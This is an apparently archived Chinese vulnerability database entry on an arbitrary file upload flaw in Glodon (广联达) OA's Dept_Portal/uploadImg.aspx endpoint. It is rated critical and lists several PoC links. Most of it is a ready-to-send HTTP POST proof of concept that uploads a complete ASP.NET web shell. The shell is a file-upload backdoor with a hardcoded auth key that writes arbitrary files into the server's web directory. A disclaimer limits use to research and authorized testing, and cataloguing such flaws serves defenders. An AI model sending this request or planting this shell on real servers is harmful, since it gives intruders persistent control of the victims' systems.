---
title: 广联达OA Dept_Portal/uploadImg.aspx 任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: 广联达
product: 广联达OA
published: '2024-06-07'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/4fb16e36-a077-463e-9f30-8252b47a2596
biupoc_url: https://poc.biu.life/ti/t0KqbFiCXCl4fOtV43bLpCt99joD8dA5cjvTIktlSUClmN-2kgfUUfpcBCvoJ64QOO7zdhVEsZUxbJNmh4pl6NgqZxNn618o3B1eiithiifKSRP0ICsVVuZ8
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%81%94%E8%BE%BEOA/%E8%81%94%E8%BE%BEOA%E6%8E%A5%E5%8F%A3uploadImg.aspx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3328345.html
- https://www.ddpoc.com/DVB-2024-6445.html
- https://blog.csdn.net/qq_44905116/article/details/137102773
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%81%94%E8%BE%BEOA/%E8%81%94%E8%BE%BEOA-UpLoadFile.aspx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
---

# 广联达OA Dept_Portal/uploadImg.aspx 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/t0KqbFiCXCl4fOtV43bLpCt99joD8dA5cjvTIktlSUClmN-2kgfUUfpcBCvoJ64QOO7zdhVEsZUxbJNmh4pl6NgqZxNn618o3B1eiithiifKSRP0ICsVVuZ8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：广联达OA
- **收录日期**：2024-06-07
- **PoC 状态**：Public

## 描述

联达OA Dept_Portal/uploadImg.aspx存在任意文件上传漏洞

## PoC

```http
POST /Dept_Portal/uploadImg.aspx HTTP/1.1
Host: {{Hostname}}
Accept: */*
Accept-Encoding: gzip, deflate
Connection: keep-alive
Content-Length: 4290
Content-Type: multipart/form-data; boundary=842ecab4f052c3c066727b1560f7ca05
User-Agent: python-requests/2.32.3

--842ecab4f052c3c066727b1560f7ca05
Content-Disposition: form-data; name="file"; filename="720713888639234.aspx"
Content-Type: application/octet-stream

<% Response.Write("SHELL READY"); %>
<%@ Page Language="C#" %>
<%@ Import Namespace="System.IO" %>

<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">

<script runat="server">
    private const string AUTHKEY = "qoo";
    private const string HEADER = "<html>\n<head>\n<title>filesystembrowser</title>\n<style type=\"text/css\"><!--\nbody,table,p,pre,form input,form select {\n font-family: \"Lucida Console\", monospace;\n font-size: 88%;\n}\n-->\n</style></head>\n<body>\n";
    private const string FOOTER = "</body>\n</html>\n";

    /// <summary>
    /// 
    /// </summary>
    /// <param name="sender"></param>
    /// <param name="e"></param>
    protected void Page_Load(object sender, EventArgs e)
    {
        try
        {
            if (Request.Params["authkey"] == null)
            {
                Response.Write(HEADER);
                Response.Write(this.GetUploadControls());
                Response.Write(FOOTER);
                return;
            }

            if (Request.Params["authkey"] != AUTHKEY)
            {
                Response.Write(HEADER);
                Response.Write(this.GetUploadControls());
                Response.Write(FOOTER);
                return;
            }
            
            if (Request.Params["operation"] != null)
            {
                if (Request.Params["operation"] == "upload")
                {
                    Response.Write(HEADER);
                    Response.Write(this.UploadFile());
                    Response.Write(FOOTER);
                }
                else
                {
                    Response.Write(HEADER);
                    Response.Write("Unknown operation");
                    Response.Write(FOOTER);
                }
            }
            else
            {
                Response.Write(HEADER);
                Response.Write(this.GetUploadControls());
                Response.Write(FOOTER);
            }
        }
        catch (Exception ex)
        {
            Response.Write(HEADER);
            Response.Write(ex.Message);
            Response.Write(FOOTER);
        }
    }

    /// <summary>
    /// 
    /// </summary>
    private string UploadFile()
    {
        try
        {
            if (Request.Params["authkey"] == null)
            {
                return string.Empty;
            }

            if (Request.Params["authkey"] != AUTHKEY)
            {
                return string.Empty;
            }
            
            if (Request.Files.Count != 1)
            {
                return "No file selected";
            }

            HttpPostedFile httpPostedFile = Request.Files[0];

            int fileLength = httpPostedFile.ContentLength;
            byte[] buffer = new byte[fileLength];
            httpPostedFile.InputStream.Read(buffer, 0, fileLength);

            FileInfo fileInfo = new FileInfo(Request.PhysicalPath);
            using (FileStream fileStream = new FileStream(Path.Combine(fileInfo.DirectoryName, Path.GetFileName(httpPostedFile.FileName)), FileMode.Create))
            {
                fileStream.Write(buffer, 0, buffer.Length);
            }

            return "File uploaded. Path: " + fileInfo.DirectoryName + "\\" + httpPostedFile.FileName;
        }
        catch (Exception ex)
        {
            return ex.ToString();
        }
    }

    /// <summary>
    /// 
    /// </summary>
    /// <returns></returns>
    private string GetUploadControls()
    {
        string temp = string.Empty;

        temp = "<form enctype=\"multipart/form-data\" action=\"?operation=upload\" method=\"post\">";
        temp += "<br>Auth Key: <input type=\"text\" name=\"authKey\"><br>";
        temp += "<br>Please specify a file: <input type=\"file\" name=\"file\"></br>";
        temp += "<div><input type=\"submit\" value=\"Send\"></div>";
        temp += "</form>";

        return temp;
    }
</script>
--842ecab4f052c3c066727b1560f7ca05--
```

独立文件：[`pocs/2024/2024_广联达oa-dept-portal-uploadimg-aspx-任意文件上传漏洞.http`](../../pocs/2024/2024_广联达oa-dept-portal-uploadimg-aspx-任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/4fb16e36-a077-463e-9f30-8252b47a2596
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%81%94%E8%BE%BEOA/%E8%81%94%E8%BE%BEOA%E6%8E%A5%E5%8F%A3uploadImg.aspx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3328345.html
- https://www.ddpoc.com/DVB-2024-6445.html
- https://blog.csdn.net/qq_44905116/article/details/137102773
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%81%94%E8%BE%BEOA/%E8%81%94%E8%BE%BEOA-UpLoadFile.aspx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
